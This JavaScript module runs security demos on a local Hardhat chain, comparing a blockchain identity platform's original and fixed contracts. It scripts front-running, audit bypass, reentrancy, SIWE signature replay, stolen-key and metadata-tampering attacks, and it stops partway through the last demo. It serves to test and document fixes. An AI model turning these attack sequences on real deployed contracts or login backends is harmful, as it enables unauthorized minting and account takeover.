/**
 * Phase 5 attack demos.
 *
 * Each demo runs the same attack twice on a local Hardhat chain:
 *   1. against the ORIGINAL code (commit e40dd55, compiled from contracts/attack-lab/v0),
 *      or, for the off-chain SIWE demo, against the real backend with its single-use
 *      nonce check switched off;
 *   2. against the FIXED code in contracts/ and backend/ as they are on this branch.
 *
 * Every on-chain step is a real transaction. Steps that revert are still sent (with a
 * fixed gas limit) and mined, so they have a transaction hash and a failed receipt too.
 * The result is a plain object that scripts/phase5/attack-demos.js writes to
 * docs/phase5/attack-results.{json,md}, and test/Phase5Attacks.test.js asserts on.
 *
 * Nothing here touches a public network: run it with the in-process Hardhat network or a
 * local `npx hardhat node`.
 */
const crypto = require("crypto");
const request = require("supertest");
const { SiweMessage } = require("siwe");
const { deployPlatform } = require("../lib/deployPlatform");
const { prepareMetadata } = require("../lib/metadata");

const GAS = 3_000_000n;
const LOW_TIP = 1_000_000_000n; // 1 gwei: an honest transaction
const HIGH_TIP = 50_000_000_000n; // 50 gwei: the attacker outbids it
const MAX_FEE = 200_000_000_000n;
const Role = { ADMIN: 0, MANAGER: 1, AUDITOR: 2, USER: 3, NONE: 4 };

function createLab(hre) {
  const { ethers, network } = hre;
  const provider = ethers.provider;

  async function setAutomine(on) {
    await network.provider.send("evm_setAutomine", [on]);
  }

  async function mine() {
    await network.provider.send("evm_mine", []);
  }

  function reasonOf(e) {
    const msg = String(e?.message || "");
    const m = msg.match(/reverted with reason string '([^']*)'/) || msg.match(/reverted with custom error '([^']*)'/);
    if (m) return m[1];
    return (
      e?.revert?.args?.[0] ||
      e?.reason ||
      e?.shortMessage?.replace(/^execution reverted: /, "").replace(/^execution reverted/, "reverted") ||
      e?.message ||
      "reverted"
    )
      .toString()
      .replace(/^"|"$/g, "");
  }

  /**
   * Sends contract.method(...args) from `from`, mines it, and returns a step record with
   * the transaction hash, block and status. A reverting call is still mined.
   */
  async function step(actor, action, contract, method, args = [], from, extra = {}) {
    const c = contract.connect(from);
    let reason = null;
    try {
      await c[method].staticCall(...args);
    } catch (e) {
      reason = reasonOf(e);
    }
    await setAutomine(false);
    let tx;
    try {
      tx = await c[method](...args, { gasLimit: GAS, ...extra });
    } finally {
      await mine();
      await setAutomine(true);
    }
    const receipt = await provider.getTransactionReceipt(tx.hash);
    return {
      actor,
      action,
      txHash: tx.hash,
      block: receipt.blockNumber,
      status: receipt.status === 1 ? "success" : "reverted",
      reason: receipt.status === 1 ? null : reason,
      gasUsed: Number(receipt.gasUsed),
      receipt
    };
  }

  /** Records an off-chain step (HTTP call) in the same shape. */
  function offchain(actor, action, httpStatus, ok, note) {
    return { actor, action, txHash: null, block: null, status: ok ? "success" : "rejected", reason: note, http: httpStatus };
  }

  async function deploy(name, args = [], from) {
    const f = await ethers.getContractFactory(name, from);
    const c = await f.deploy(...args);
    await c.waitForDeployment();
    return c;
  }

  async function auditEntriesIn(platformCore, fromBlock, toBlock = fromBlock) {
    return platformCore.queryFilter(platformCore.filters.AuditEntry(), fromBlock, toBlock);
  }

  /** The original (e40dd55) deployment, wired exactly as the original deploy.js did. */
  async function deployV0(deployer, { wireAssetNFT = true } = {}) {
    const did = await deploy("V0DIDRegistry", [], deployer);
    const rbac = await deploy("V0RBACManager", [await did.getAddress()], deployer);
    const nft = await deploy("V0AssetNFT", [await rbac.getAddress()], deployer);
    const core = await deploy(
      "V0PlatformCore",
      [await did.getAddress(), await rbac.getAddress(), await nft.getAddress()],
      deployer
    );
    await (await did.connect(deployer).setRegistrar(await core.getAddress())).wait();
    await (await rbac.connect(deployer).setOrchestrator(await core.getAddress())).wait();
    if (wireAssetNFT) await (await nft.connect(deployer).setOrchestrator(await core.getAddress())).wait();
    return { did, rbac, nft, core };
  }

  async function deployFixed() {
    return deployPlatform(ethers, { adminTransferDelay: 3600 });
  }

  /** Strips the bulky receipt before results are written out. */
  function clean(steps) {
    return steps.map(({ receipt, ...s }) => s);
  }

  async function signers() {
    const s = await ethers.getSigners();
    return {
      admin: s[0],
      manager: s[1],
      user: s[2],
      attacker: s[3],
      accomplice: s[4],
      buyer: s[5],
      outsider: s[6]
    };
  }

  // -----------------------------------------------------------------------------------
  // A1. Unauthorized mint by front-running the one-time wiring call (review finding F1)
  // -----------------------------------------------------------------------------------
  async function a1UnauthorizedMint() {
    const { admin, attacker, user } = await signers();

    // Original code: AssetNFT.setOrchestrator has no access check.
    const v0 = await deployV0(admin, { wireAssetNFT: false });
    await (await v0.did.connect(user).registerDID("0xuserkey", "")).wait();
    const coreAddr = await v0.core.getAddress();
    const nftAddr = await v0.nft.getAddress();

    await setAutomine(false);
    const honest = await v0.nft
      .connect(admin)
      .setOrchestrator(coreAddr, { gasLimit: GAS, maxPriorityFeePerGas: LOW_TIP, maxFeePerGas: MAX_FEE });
    // The attacker watches the mempool, sees the deployer's pending wiring call and
    // outbids it with its own address.
    const pending = await network.provider.send("eth_getBlockByNumber", ["pending", true]);
    const seen = pending.transactions.find(
      (t) => t.to?.toLowerCase() === nftAddr.toLowerCase() && t.input.startsWith(v0.nft.interface.getFunction("setOrchestrator").selector)
    );
    const front = await v0.nft
      .connect(attacker)
      .setOrchestrator(attacker.address, { gasLimit: GAS, maxPriorityFeePerGas: HIGH_TIP, maxFeePerGas: MAX_FEE });
    await mine();
    await setAutomine(true);
    const rFront = await provider.getTransactionReceipt(front.hash);
    const rHonest = await provider.getTransactionReceipt(honest.hash);
    const order1 = (await provider.getBlock(rFront.blockNumber)).transactions;
    const vSteps = [
      {
        actor: "attacker",
        action: `sees the deployer's pending tx ${seen?.hash?.slice(0, 10)}… in the mempool and sends setOrchestrator(attacker) with a 50x higher tip (mined at position ${order1.indexOf(front.hash)} of the block)`,
        txHash: front.hash,
        block: rFront.blockNumber,
        status: rFront.status === 1 ? "success" : "reverted",
        reason: null
      },
      {
        actor: "deployer",
        action: `setOrchestrator(PlatformCore), the deploy script's wiring call (position ${order1.indexOf(honest.hash)})`,
        txHash: honest.hash,
        block: rHonest.blockNumber,
        status: rHonest.status === 1 ? "success" : "reverted",
        reason: rHonest.status === 1 ? null : "V0AssetNFT: orchestrator already set"
      }
    ];
    const mintStep = await step(
      "attacker",
      "mintAsset directly on AssetNFT: no role, no DID, no PlatformCore",
      v0.nft,
      "mintAsset",
      [attacker.address, "Admin badge", "self-issued", "CREDENTIAL", "", "ipfs://fake"],
      attacker
    );
    vSteps.push(mintStep);
    const v0Owner = mintStep.status === "success" ? await v0.nft.ownerOf(0) : null;
    const vulnerable = {
      steps: clean(vSteps),
      attackSucceeded: mintStep.status === "success" && v0Owner === attacker.address,
      summary: "attacker takes the minter seat and mints",
      result:
        "The attacker became the permanent orchestrator, minted itself a token with no role and no DID, and the deployer's own wiring call failed. No AuditEntry was written."
    };

    // Fixed code: setCore is deployer-only; every write is onlyCore.
    const did = await deploy("DIDRegistry", [], admin);
    const rbac = await deploy("RBACManager", [await did.getAddress(), 3600], admin);
    const nft = await deploy("AssetNFT", [], admin);
    const vc = await deploy("CredentialRegistry", [], admin);
    const core = await deploy(
      "PlatformCore",
      [await did.getAddress(), await rbac.getAddress(), await nft.getAddress(), await vc.getAddress()],
      admin
    );
    const fixedCore = await core.getAddress();
    for (const c of [did, rbac, vc]) await (await c.connect(admin).setCore(fixedCore)).wait();
    await setAutomine(false);
    const honest2 = await nft
      .connect(admin)
      .setCore(fixedCore, { gasLimit: GAS, maxPriorityFeePerGas: LOW_TIP, maxFeePerGas: MAX_FEE });
    const front2 = await nft
      .connect(attacker)
      .setCore(attacker.address, { gasLimit: GAS, maxPriorityFeePerGas: HIGH_TIP, maxFeePerGas: MAX_FEE });
    await mine();
    await setAutomine(true);
    const rf2 = await provider.getTransactionReceipt(front2.hash);
    const rh2 = await provider.getTransactionReceipt(honest2.hash);
    const order2 = (await provider.getBlock(rf2.blockNumber)).transactions;
    const fSteps = [
      {
        actor: "attacker",
        action: `front-runs setCore(attacker) with a 50x higher tip (mined at position ${order2.indexOf(front2.hash)} of the block)`,
        txHash: front2.hash,
        block: rf2.blockNumber,
        status: rf2.status === 1 ? "success" : "reverted",
        reason: rf2.status === 1 ? null : "AssetNFT: caller is not deployer"
      },
      {
        actor: "deployer",
        action: `setCore(PlatformCore) from the deployer (position ${order2.indexOf(honest2.hash)})`,
        txHash: honest2.hash,
        block: rh2.blockNumber,
        status: rh2.status === 1 ? "success" : "reverted",
        reason: null
      }
    ];
    fSteps.push(
      await step(
        "attacker",
        "mint directly on AssetNFT",
        nft,
        "mint",
        [attacker.address, 0, "bafy-fake", ethers.id("fake"), attacker.address],
        attacker
      )
    );
    fSteps.push(
      await step(
        "attacker",
        "mintCredential through PlatformCore with no role",
        core,
        "mintCredential",
        [user.address, "bafy-fake", ethers.id("fake")],
        attacker
      )
    );
    const fixed = {
      steps: clean(fSteps),
      attackSucceeded:
        (await nft.core()) !== fixedCore || (await nft.totalSupply()) > 0n || fSteps.some((s, i) => i !== 1 && s.status === "success"),
      summary: "blocked",
      result:
        "The front-run setCore reverted (caller is not deployer) even though it was mined first; the deployer's call succeeded. Both mint attempts reverted and the supply stayed at 0."
    };

    return {
      id: "A1",
      title: "Unauthorized mint by front-running the wiring call",
      stride: "Elevation of privilege",
      source: "Review finding F1; architecture demo 'unauthorized mint (missing role check)'",
      vulnerable,
      fixed
    };
  }

  // -----------------------------------------------------------------------------------
  // A2. Audit bypass by calling the base contracts directly (F4)
  // -----------------------------------------------------------------------------------
  async function a2AuditBypass() {
    const { admin, attacker } = await signers();

    const v0 = await deployV0(admin);
    await (await v0.did.connect(attacker).registerDID("0xattackerkey", "")).wait();
    const vSteps = [
      await step("admin", "assignRole(attacker, MANAGER) directly on RBACManager", v0.rbac, "assignRole", [attacker.address, Role.MANAGER], admin),
      await step(
        "attacker",
        "mintAsset directly on AssetNFT (now a Manager)",
        v0.nft,
        "mintAsset",
        [attacker.address, "Server room key", "", "ACCESS", "", "ipfs://x"],
        attacker
      )
    ];
    const vFrom = vSteps[0].block;
    const vAudit = await auditEntriesIn(v0.core, vFrom, vSteps[1].block);
    const vulnerable = {
      steps: clean(vSteps),
      auditEntries: vAudit.length,
      attackSucceeded: vSteps.every((s) => s.status === "success") && vAudit.length === 0,
      summary: "role grant and mint with 0 audit entries",
      result: `A role was granted and a token minted with ${vAudit.length} AuditEntry events: the audit trail shows nothing.`
    };

    const f = await deployFixed();
    await (await f.platformCore.connect(attacker).registerIdentity("0xattackerkey", "")).wait();
    const fSteps = [
      await step("admin", "assignRole directly on RBACManager", f.rbacManager, "assignRole", [admin.address, attacker.address, Role.MANAGER], admin),
      await step(
        "admin",
        "mint directly on AssetNFT",
        f.assetNFT,
        "mint",
        [attacker.address, 1, "bafy-x", ethers.id("x"), admin.address],
        admin
      ),
      await step("admin", "registerDID directly on DIDRegistry", f.didRegistry, "registerDID", [admin.address, "0xk", ""], admin),
      await step("admin", "the same grant through PlatformCore", f.platformCore, "assignRole", [attacker.address, Role.MANAGER], admin)
    ];
    const audited = await auditEntriesIn(f.platformCore, fSteps[3].block);
    const fixed = {
      steps: clean(fSteps),
      auditEntries: audited.length,
      attackSucceeded: fSteps.slice(0, 3).some((s) => s.status === "success") || audited.length !== 1,
      summary: "blocked; facade writes exactly 1 entry",
      result:
        "All three direct calls reverted (caller is not PlatformCore), even from the admin. The same grant through PlatformCore succeeded and wrote exactly 1 AuditEntry."
    };

    return {
      id: "A2",
      title: "Audit bypass by calling base contracts directly",
      stride: "Repudiation, Tampering",
      source: "Review finding F4; architecture demo 'audit bypass by calling AssetNFT directly'",
      vulnerable,
      fixed
    };
  }

  // -----------------------------------------------------------------------------------
  // A3. Reentrancy through the ERC-721 receive callback (P14)
  // -----------------------------------------------------------------------------------
  async function a3Reentrancy() {
    const { admin, manager, attacker, accomplice } = await signers();

    // Original: _safeMint calls onERC721Received before the token's record is written.
    const v0 = await deployV0(admin);
    const holder = await deploy("ReentrantHolder", [await v0.nft.getAddress()], attacker);
    await (await holder.connect(attacker).act(await v0.did.getAddress(), v0.did.interface.encodeFunctionData("registerDID", ["0xcontractkey", ""]))).wait();
    await (await v0.did.connect(manager).registerDID("0xmanagerkey", "")).wait();
    await (await v0.core.connect(admin).assignRole(manager.address, Role.MANAGER)).wait();
    // Inside the callback: move the token on to an accomplice who has no DID.
    await (await holder.connect(attacker).arm(v0.nft.interface.encodeFunctionData("transferAsset", [0, accomplice.address, ""]))).wait();
    const holderAddr = await holder.getAddress();
    const holderDid = (await v0.did.getDIDDocument(holderAddr)).did;
    const mintStep = await step(
      "manager",
      "mintAndAllocateAsset to the attacker's contract (it has a DID)",
      v0.core,
      "mintAndAllocateAsset",
      [holderAddr, "Clearance L3", "", "CREDENTIAL", "ipfs://c"],
      manager
    );
    const owner = await v0.nft.ownerOf(0);
    const recorded = (await v0.nft.getAssetMetadata(0)).ownerDID;
    const accompliceHasDID = await v0.did.hasDID(accomplice.address);
    const audit = await auditEntriesIn(v0.core, mintStep.block);
    const vulnerable = {
      steps: clean([mintStep]),
      callbacks: Number(await holder.callbacks()),
      reentrySucceeded: await holder.reentrySucceeded(),
      finalOwner: owner,
      recordedOwnerDID: recorded,
      attackSucceeded: owner === accomplice.address && !accompliceHasDID && recorded === holderDid,
      summary: "token handed to an address with no DID, record wrong",
      result: `onERC721Received ran ${Number(await holder.callbacks())} time(s). Inside it the contract re-entered transferAsset and passed the token to an address with no DID. The mint then finished and wrote ownerDID = ${holderDid.slice(0, 22)}…, so the record and ${audit.length} AuditEntry events name the contract while the real owner is the accomplice. The hop is in no audit entry.`
    };

    // Fixed: _mint (no callback); credentials are soulbound; transfers only via PlatformCore.
    const f = await deployFixed();
    const holder2 = await deploy("ReentrantHolder", [await f.assetNFT.getAddress()], attacker);
    const h2 = await holder2.getAddress();
    await (await holder2.connect(attacker).act(await f.platformCore.getAddress(), f.platformCore.interface.encodeFunctionData("registerIdentity", ["0xcontractkey", ""]))).wait();
    await (await f.platformCore.connect(manager).registerIdentity("0xmanagerkey", "")).wait();
    await (await f.platformCore.connect(admin).assignRole(manager.address, Role.MANAGER)).wait();
    await (await holder2.connect(attacker).arm(f.assetNFT.interface.encodeFunctionData("transferFrom", [h2, accomplice.address, 0]))).wait();
    const m = prepareMetadata({ name: "Clearance L3", tokenType: "CREDENTIAL" });
    const m2 = prepareMetadata({ name: "Laptop", tokenType: "ASSET" });
    const fSteps = [
      await step("manager", "mintCredential to the attacker's contract", f.platformCore, "mintCredential", [h2, m.cid, m.contentHash], manager),
      await step("manager", "mintAsset to the attacker's contract", f.platformCore, "mintAsset", [h2, m2.cid, m2.contentHash], manager)
    ];
    const tf = f.assetNFT.interface.encodeFunctionData("transferFrom", [h2, accomplice.address, 0]);
    fSteps.push(await step("attacker", "contract calls transferFrom on its credential afterwards", holder2, "act", [await f.assetNFT.getAddress(), tf], attacker));
    const tf2 = f.assetNFT.interface.encodeFunctionData("transferFrom", [h2, accomplice.address, 1]);
    fSteps.push(await step("attacker", "contract calls transferFrom on its asset", holder2, "act", [await f.assetNFT.getAddress(), tf2], attacker));
    const callbacks = Number(await holder2.callbacks());
    const fixed = {
      steps: clean(fSteps),
      callbacks,
      finalOwner: await f.assetNFT.ownerOf(0),
      attackSucceeded: callbacks > 0 || (await f.assetNFT.ownerOf(0)) !== h2 || (await f.assetNFT.ownerOf(1)) !== h2,
      summary: "no callback, nothing to re-enter",
      result: `Both mints used _mint, so onERC721Received was called ${callbacks} times and there was no point to re-enter from. Later transfer attempts reverted (transfers only through PlatformCore). Both tokens stayed with the contract.`
    };

    return {
      id: "A3",
      title: "Reentrancy through the ERC-721 receive callback",
      stride: "Tampering, Repudiation",
      source: "Architecture demo; Atzei et al. 2017 [P14]",
      vulnerable,
      fixed
    };
  }

  // -----------------------------------------------------------------------------------
  // A4. SIWE signature replay (off-chain)
  // -----------------------------------------------------------------------------------
  async function startBackend(f, { replayable }) {
    const { openDb } = require("../../backend/src/db");
    const { createChain } = require("../../backend/src/chain");
    const { Indexer } = require("../../backend/src/indexer");
    const { createVault } = require("../../backend/src/vault");
    const { createApp } = require("../../backend/src/app");
    const realDb = await openDb({ dataDir: ":memory:" });
    // The vulnerable variant is the real backend with one line of SQL changed: the nonce
    // is still checked for existence and expiry, but no longer for having been used.
    const db = replayable
      ? {
          ...realDb,
          query: (sql, params) => realDb.query(sql.replace("AND used_at IS NULL", ""), params)
        }
      : realDb;
    const names = ["DIDRegistry", "RBACManager", "AssetNFT", "CredentialRegistry", "PlatformCore"];
    const abis = {};
    for (const n of names) abis[n] = (await hre.artifacts.readArtifact(n)).abi;
    const deployment = {
      addresses: {
        DIDRegistry: await f.didRegistry.getAddress(),
        RBACManager: await f.rbacManager.getAddress(),
        AssetNFT: await f.assetNFT.getAddress(),
        CredentialRegistry: await f.credentialRegistry.getAddress(),
        PlatformCore: await f.platformCore.getAddress(),
        chainId: Number((await provider.getNetwork()).chainId),
        deployBlock: f.deployBlock
      },
      abis
    };
    const chain = createChain(provider, deployment);
    const config = {
      siweDomains: ["localhost:3000"],
      jwtSecret: crypto.randomBytes(32).toString("hex"),
      sessionTtlSeconds: 900,
      nonceTtlSeconds: 300,
      secureCookies: false,
      seedIpfsDir: null
    };
    const app = createApp({
      db,
      chain,
      indexer: new Indexer({ db, chain, confirmations: 0 }),
      vault: createVault(crypto.randomBytes(32)),
      config,
      log: () => {}
    });
    return { app, db: realDb, close: () => realDb.close() };
  }

  async function a4SiweReplay() {
    const { manager, admin } = await signers();
    const f = await deployFixed();
    await (await f.platformCore.connect(manager).registerIdentity("0xmanagerkey", "")).wait();
    await (await f.platformCore.connect(admin).assignRole(manager.address, Role.MANAGER)).wait();
    const chainId = Number((await provider.getNetwork()).chainId);

    async function run(replayable) {
      const be = await startBackend(f, { replayable });
      try {
        const victim = request.agent(be.app);
        const { body } = await victim.get("/api/auth/nonce");
        const message = new SiweMessage({
          domain: "localhost:3000",
          address: manager.address,
          statement: "Sign in to BlockID",
          uri: "http://localhost:3000",
          version: "1",
          chainId,
          nonce: body.nonce,
          issuedAt: new Date().toISOString(),
          // The DID the manager typed on the login page.
          resources: [await f.didRegistry.getDIDDocument(manager.address).then((d) => d.did)]
        }).prepareMessage();
        const signature = await manager.signMessage(message);
        const login = await victim.post("/api/auth/verify").send({ message, signature });
        // The attacker captured {message, signature} (proxy log, browser extension, XSS)
        // and replays it from its own client, with no access to the wallet.
        const attacker = request.agent(be.app);
        const replay = await attacker.post("/api/auth/verify").send({ message, signature });
        const me = await attacker.get("/api/auth/me");
        return [
          offchain("manager", `signs in with SIWE nonce ${body.nonce}`, login.status, login.status === 200, null),
          offchain(
            "attacker",
            "replays the captured message and signature from another client",
            replay.status,
            replay.status === 200,
            replay.body.error || null
          ),
          offchain(
            "attacker",
            "calls /api/auth/me with the replayed session",
            me.status,
            me.status === 200,
            me.status === 200 ? `logged in as ${me.body.address} (${me.body.roleName})` : me.body.error
          )
        ];
      } finally {
        await be.close();
      }
    }

    const v = await run(true);
    const x = await run(false);
    return {
      id: "A4",
      title: "SIWE signature replay",
      stride: "Spoofing",
      source: "Architecture demo; EIP-4361 [P7]; Phase 3 gate",
      vulnerableTarget: "Real backend with the single-use check removed from the nonce SQL (the original code had no login at all)",
      vulnerable: {
        steps: v,
        attackSucceeded: v[1].status === "success" && v[2].status === "success",
        summary: "replay gives the attacker a Manager session",
        result: "The replayed message was accepted (HTTP 200) and the attacker got a Manager session without the wallet."
      },
      fixed: {
        steps: x,
        attackSucceeded: x[1].status === "success" || x[2].status === "success",
        summary: "blocked (HTTP 401)",
        result: "The replay was rejected (HTTP 401, nonce already used) and no session cookie was issued."
      }
    };
  }

  // -----------------------------------------------------------------------------------
  // A5. Compromised Manager key, contained by revocation
  // -----------------------------------------------------------------------------------
  async function a5CompromisedManager() {
    const { admin, manager, accomplice, buyer } = await signers();
    const stolen = manager; // the attacker holds the Manager's private key

    const v0 = await deployV0(admin);
    for (const s of [manager, accomplice, buyer]) await (await v0.did.connect(s).registerDID("0xk", "")).wait();
    await (await v0.core.connect(admin).assignRole(manager.address, Role.MANAGER)).wait();
    const vSteps = [
      await step("attacker (stolen Manager key)", "mints a rogue clearance token to an accomplice", v0.core, "mintAndAllocateAsset", [accomplice.address, "Clearance L5", "", "CREDENTIAL", "ipfs://r"], stolen),
      await step("admin", "revokeRole(Manager)", v0.core, "revokeRole", [manager.address], admin),
      await step("admin", "revokeAsset(rogue token)", v0.core, "revokeAsset", [0], admin),
      await step("attacker (stolen Manager key)", "tries to mint again", v0.core, "mintAndAllocateAsset", [accomplice.address, "Clearance L5", "", "CREDENTIAL", "ipfs://r"], stolen),
      await step("accomplice", "moves the revoked token with the standard ERC-721 transferFrom", v0.nft, "transferFrom", [accomplice.address, buyer.address, 0], accomplice)
    ];
    const vulnerable = {
      steps: clean(vSteps),
      attackSucceeded: vSteps[4].status === "success",
      summary: "revoked rogue token keeps moving",
      result:
        "Revoking the role stopped new mints, but there is no pause, and the revoked token still moved with the inherited transferFrom (no audit entry): revocation did not contain the rogue token."
    };

    const f = await deployFixed();
    for (const s of [admin, manager, accomplice, buyer]) await (await f.platformCore.connect(s).registerIdentity("0xk", "")).wait();
    await (await f.platformCore.connect(admin).assignRole(manager.address, Role.MANAGER)).wait();
    const c = prepareMetadata({ name: "Clearance L5", tokenType: "CREDENTIAL" });
    const a = prepareMetadata({ name: "Server room key", tokenType: "ASSET" });
    const fSteps = [
      await step("attacker (stolen Manager key)", "mints a rogue credential to an accomplice", f.platformCore, "mintCredential", [accomplice.address, c.cid, c.contentHash], stolen),
      await step("attacker (stolen Manager key)", "mints a rogue asset to the accomplice", f.platformCore, "mintAsset", [accomplice.address, a.cid, a.contentHash], stolen),
      await step("admin", "pause(): the platform freezes in one transaction", f.platformCore, "pause", [], admin),
      await step("attacker (stolen Manager key)", "tries to mint while paused", f.platformCore, "mintCredential", [accomplice.address, c.cid, c.contentHash], stolen),
      await step("attacker (stolen Manager key)", "tries to revoke a legitimate token while paused", f.platformCore, "revokeToken", [0], stolen),
      await step("admin", "revokeRole(Manager) while paused (P5-1)", f.platformCore, "revokeRole", [manager.address], admin),
      await step("admin", "revokeToken(rogue credential) while paused", f.platformCore, "revokeToken", [0], admin),
      await step("admin", "revokeToken(rogue asset) while paused", f.platformCore, "revokeToken", [1], admin),
      await step("admin", "unpause()", f.platformCore, "unpause", [], admin),
      await step("attacker (stolen Manager key)", "tries to mint after unpause", f.platformCore, "mintCredential", [accomplice.address, c.cid, c.contentHash], stolen),
      await step("accomplice", "tries transferFrom on the rogue asset", f.assetNFT, "transferFrom", [accomplice.address, buyer.address, 1], accomplice),
      await step("accomplice", "tries requestTransfer on the rogue asset", f.platformCore, "requestTransfer", [1, buyer.address], accomplice)
    ];
    const byStolen = (await f.platformCore.queryFilter(f.platformCore.filters.AuditEntry(null, null, manager.address))).length;
    const fixed = {
      steps: clean(fSteps),
      auditEntriesByStolenKey: byStolen,
      attackSucceeded: [3, 4, 9, 10, 11].some((i) => fSteps[i].status === "success") || !(await f.assetNFT.isRevoked(1)),
      summary: "2 rogue mints before detection; contained while paused",
      result: `Two rogue tokens were minted before detection (prevention is impossible once a key is stolen). Pause froze the platform; the admin then revoked the role and both tokens while still paused, so the stolen key had no window. Every later attempt reverted, the rogue tokens are locked for good, and the audit trail lists all ${byStolen} actions taken with the stolen key.`
    };

    return {
      id: "A5",
      title: "Compromised Manager key, contained by revocation",
      stride: "Elevation of privilege, Denial of service",
      source: "Architecture demo; review findings F5, F8; Phase 5 finding P5-1",
      vulnerable,
      fixed
    };
  }

  // -----------------------------------------------------------------------------------
  // A6. Front-running a role revocation (P15)
  // -----------------------------------------------------------------------------------
  async function a6FrontRunRevocation() {
    const { admin, manager, accomplice, buyer } = await signers();

    async function race(coreC, revokeArgs, mintMethod, mintArgs) {
      await setAutomine(false);
      const revoke = await coreC.connect(admin).revokeRole(...revokeArgs, { gasLimit: GAS, maxPriorityFeePerGas: LOW_TIP, maxFeePerGas: MAX_FEE });
      const pending = await network.provider.send("eth_getBlockByNumber", ["pending", true]);
      const seen = pending.transactions.some((t) => t.hash === revoke.hash);
      const mint = await coreC.connect(manager)[mintMethod](...mintArgs, { gasLimit: GAS, maxPriorityFeePerGas: HIGH_TIP, maxFeePerGas: MAX_FEE });
      await mine();
      await setAutomine(true);
      const rm = await provider.getTransactionReceipt(mint.hash);
      const rr = await provider.getTransactionReceipt(revoke.hash);
      const block = await provider.getBlock(rm.blockNumber);
      return {
        seen,
        sameBlock: rm.blockNumber === rr.blockNumber,
        mintFirst: block.transactions.indexOf(mint.hash) < block.transactions.indexOf(revoke.hash),
        steps: [
          {
            actor: "admin",
            action: "sends revokeRole(Manager) with a normal 1 gwei tip",
            txHash: revoke.hash,
            block: rr.blockNumber,
            status: rr.status === 1 ? "success" : "reverted",
            reason: null
          },
          {
            actor: "attacker (stolen Manager key)",
            action: `sees it in the pending block (${seen ? "seen" : "not seen"}) and sends a mint with a 50 gwei tip`,
            txHash: mint.hash,
            block: rm.blockNumber,
            status: rm.status === 1 ? "success" : "reverted",
            reason: null
          }
        ]
      };
    }

    const v0 = await deployV0(admin);
    for (const s of [manager, accomplice, buyer]) await (await v0.did.connect(s).registerDID("0xk", "")).wait();
    await (await v0.core.connect(admin).assignRole(manager.address, Role.MANAGER)).wait();
    const v = await race(v0.core, [manager.address], "mintAndAllocateAsset", [accomplice.address, "Clearance L5", "", "CREDENTIAL", "ipfs://r"]);
    v.steps.push(await step("admin", "revokeAsset(rogue token) afterwards", v0.core, "revokeAsset", [0], admin));
    v.steps.push(await step("accomplice", "moves the revoked token with transferFrom", v0.nft, "transferFrom", [accomplice.address, buyer.address, 0], accomplice));

    const f = await deployFixed();
    for (const s of [admin, manager, accomplice, buyer]) await (await f.platformCore.connect(s).registerIdentity("0xk", "")).wait();
    await (await f.platformCore.connect(admin).assignRole(manager.address, Role.MANAGER)).wait();
    const c = prepareMetadata({ name: "Clearance L5", tokenType: "CREDENTIAL" });
    const x = await race(f.platformCore, [manager.address], "mintCredential", [accomplice.address, c.cid, c.contentHash]);
    const rogue = await auditEntriesIn(f.platformCore, x.steps[1].block);
    const rogueMint = rogue.find((e) => e.args.actor === manager.address && e.args.tokenId !== ethers.MaxUint256);
    x.steps.push(await step("admin", "finds the rogue mint in the audit trail (same block, actor = revoked key) and revokes it", f.platformCore, "revokeToken", [rogueMint.args.tokenId], admin));
    x.steps.push(await step("accomplice", "tries transferFrom on the revoked credential", f.assetNFT, "transferFrom", [accomplice.address, buyer.address, rogueMint.args.tokenId], accomplice));

    return {
      id: "A6",
      title: "Front-running a role revocation",
      stride: "Elevation of privilege",
      source: "Architecture demo; Eskandari et al. 2019 [P15]",
      vulnerable: {
        steps: clean(v.steps),
        frontRunLanded: v.mintFirst && v.steps[1].status === "success",
        attackSucceeded: v.steps[3].status === "success",
        summary: "front-run lands and the token keeps moving",
        result:
          "The attacker's mint was ordered before the revocation in the same block. The admin revoked the token, but it still moved with transferFrom: the front-run gain was kept."
      },
      fixed: {
        steps: clean(x.steps),
        frontRunLanded: x.mintFirst && x.steps[1].status === "success",
        attackSucceeded: x.steps[3].status === "success",
        summary: "front-run still lands (residual risk); token revoked and frozen",
        result:
          "The front-run still landed: no contract can stop a transaction ordered before the revocation (residual risk). It was contained: the audit trail shows the mint by the revoked key in the revocation block, the admin revoked the token, and it can never move."
      }
    };
  }

  // -----------------------------------------------------------------------------------
  // A7. Tampered IPFS metadata caught by the on-chain hash
  // -----------------------------------------------------------------------------------
  async function a7TamperedMetadata() {
    const { admin, manager, user } = await signers();

    const v0 = await deployV0(admin);
    for (const s of [manager, user]) await (await v0.did.connect(s).registerDID("0xk", "")).wait();
    await (await v0.core.connect(admin).assignRole(manager.address, Role.MANAGER)).wait();
    const original = JSON.stringify({ name: "Clearance", level: 1 });
    const tampered = JSON.stringify({ name: "Clearance", level: 5 });
    const vMint = await step("manager", "mints a clearance token with tokenURI ipfs://mock-1", v0.core, "mintAndAllocateAsset", [user.address, "Clearance", "", "CREDENTIAL", "ipfs://mock-1"], manager);
    const meta = await v0.nft.getAssetMetadata(0);
    const hasHash = Object.keys(meta.toObject ? meta.toObject() : meta).some((k) => /hash/i.test(k));
    const vulnerable = {
      steps: clean([vMint]),
      storedFields: Object.keys(meta.toObject()),
      offchain: { original, servedAfterTamper: tampered, verdict: hasHash ? "checked" : "accepted (nothing on-chain to compare with)" },
      attackSucceeded: !hasHash,
      summary: "tampered file accepted",
      result:
        `The original contract stores ${Object.keys(meta.toObject()).join(", ")} and a free-text tokenURI, but no hash.` +
        " When the file behind it is changed from level 1 to level 5, nothing on-chain can show it: the tampered file is shown as genuine."
    };

    const f = await deployFixed();
    for (const s of [manager, user]) await (await f.platformCore.connect(s).registerIdentity("0xk", "")).wait();
    await (await f.platformCore.connect(admin).assignRole(manager.address, Role.MANAGER)).wait();
    const be = await startBackend(f, { replayable: false });
    try {
      const m = prepareMetadata({ name: "Clearance L1", description: "level 1", tokenType: "CREDENTIAL" });
      await be.db.query("INSERT INTO metadata_objects (cid, content_hash, body, uploaded_by) VALUES ($1,$2,$3,$4)", [
        m.cid,
        m.contentHash,
        m.json,
        manager.address.toLowerCase()
      ]);
      const fMint = await step("manager", "mints a credential with its CID and keccak256 content hash", f.platformCore, "mintCredential", [user.address, m.cid, m.contentHash], manager);
      const before = await request(be.app).get("/api/public/tokens/0");
      // The attacker controls the storage behind the gateway and edits the file in place.
      const forged = m.json.replace("level 1", "level 5").replace("Clearance L1", "Clearance L5");
      await be.db.query("UPDATE metadata_objects SET body = $1 WHERE cid = $2", [forged, m.cid]);
      const after = await request(be.app).get("/api/public/tokens/0");
      return {
        id: "A7",
        title: "Tampered IPFS metadata caught by the on-chain hash",
        stride: "Tampering",
